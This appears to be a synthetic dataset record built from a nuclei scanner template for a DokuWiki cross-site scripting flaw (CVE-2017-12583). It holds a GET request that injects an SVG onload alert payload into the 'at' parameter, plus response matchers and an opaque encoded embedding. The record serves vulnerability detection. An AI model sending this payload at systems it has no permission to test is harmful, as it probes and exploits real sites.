# Slot: e513bcc77aadda28
## Domain
security/nuclei/medium

## Invariant
DokuWiki - Cross-Site Scripting

## Context
tags: cve, cve2017, xss, dokuwiki, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2017/CVE-2017-12583.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/dokuwiki/doku.php?id=wiki:welcome&at=<svg%20onload=alert(document.domain)>']

## Gate
- word part=body values=['Unable to parse at parameter "<svg onload=alert(document.domain)>".</div>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4+b++Rn89gb1Bgf5CxEQ+/YXAgQLAxLd8AsJ6/rJBPf8/QgGA/8FFhEB9f77+Pf5//wS8/QB/vYaEPr+AgfIHf8U9e4DAPgD/Rn9Cf/s//L2CPn6CA4EGxEA+/gyAOD9HQABf/wA9/0a9+3dBgUFDB7g/+j6BwUJBP4NBwMRAxb/CvkDAgsMCQQIDfYEAwHw+BT4GP/vBiPt/PEKB/7/BQrr+zID0QkdAPbu/fX4Cf4DEQEU/fnnGwsA8/cG/u/t/AcKDfwHDPImGPn95v0HBP4E3wQHBuz98hoSBekC7Ybo8gXp7QL3/QocFfXL9A8b6fsF+vH67QsDMgIN6QH7BdcZ/gYMBvzz/AXpD/r05Q73AQ/7G/cH7gT9AQ0A7u8RAhD0HwL8HfIKChXr9voTCAAGBQYT7vscDent8/kSAZ4EBQ35/BbX5wwRDff+/RYb9AYF8wk+GP8F6w0HBuD7DxgNBAH4CPT1+/T5B/AI+Qrx/QjjAQ4NDPDz8gT3CRLx

## Metadata
- source: marked
- severity: medium
